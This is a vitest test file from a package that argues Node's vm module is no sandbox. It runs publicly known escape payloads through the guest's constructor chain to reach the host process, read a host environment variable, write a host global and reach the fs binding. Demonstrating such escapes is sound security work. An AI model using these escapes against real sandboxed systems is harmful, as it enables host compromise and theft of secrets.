/**
 * The claim this package is built on, demonstrated rather than asserted.
 *
 * Every one of these escapes is publicly documented and none is novel. They are
 * here because "vm is not a sandbox" is repeated constantly and believed
 * rarely — a passing test is harder to argue with than a sentence in a README.
 */

import { describe, expect, it } from 'vitest';
import vm from 'node:vm';

describe('node:vm is not a security boundary', () => {
  it('escapes to the host process in three lines', () => {
    // The classic. The guest's own object constructor reaches the host's
    // Function constructor, which evaluates in the host realm.
    const escaped = vm.runInNewContext(`
      const F = this.constructor.constructor;
      F('return process')();
    `);

    expect(escaped).toBeDefined();
    expect(typeof escaped.exit).toBe('function');
  });

  it('reads host environment variables once escaped', () => {
    process.env.SANDBOX_CANARY = 'leaked';
    try {
      const stolen = vm.runInNewContext(`
        this.constructor.constructor('return process.env.SANDBOX_CANARY')();
      `);
      expect(stolen).toBe('leaked');
    } finally {
      delete process.env.SANDBOX_CANARY;
    }
  });

  it('mutates a host global from inside the "sandbox"', () => {
    // The most direct demonstration there is: guest code reaches out and
    // writes to the host realm. Nothing about the vm boundary prevented it.
    vm.runInNewContext(`
      this.constructor.constructor('globalThis.__escaped = "guest was here"')();
    `);

    expect((globalThis as Record<string, unknown>).__escaped).toBe('guest was here');
    delete (globalThis as Record<string, unknown>).__escaped;
  });

  it('reaches the internal filesystem binding once escaped', () => {
    const open = vm.runInNewContext(`
      this.constructor.constructor('return process.binding("fs").open')();
    `);
    expect(typeof open).toBe('function');
  });

  it('cannot be stopped by a timeout it never yields to', () => {
    // vm's own `timeout` option does work for synchronous code — but only
    // because V8 can interrupt the isolate. The same is not true of a
    // setTimeout in your own thread, which is what most home-made sandboxes
    // rely on. See timeout.test.ts for that half.
    expect(() => vm.runInNewContext('while (true) {}', {}, { timeout: 50 })).toThrow();
  });
});
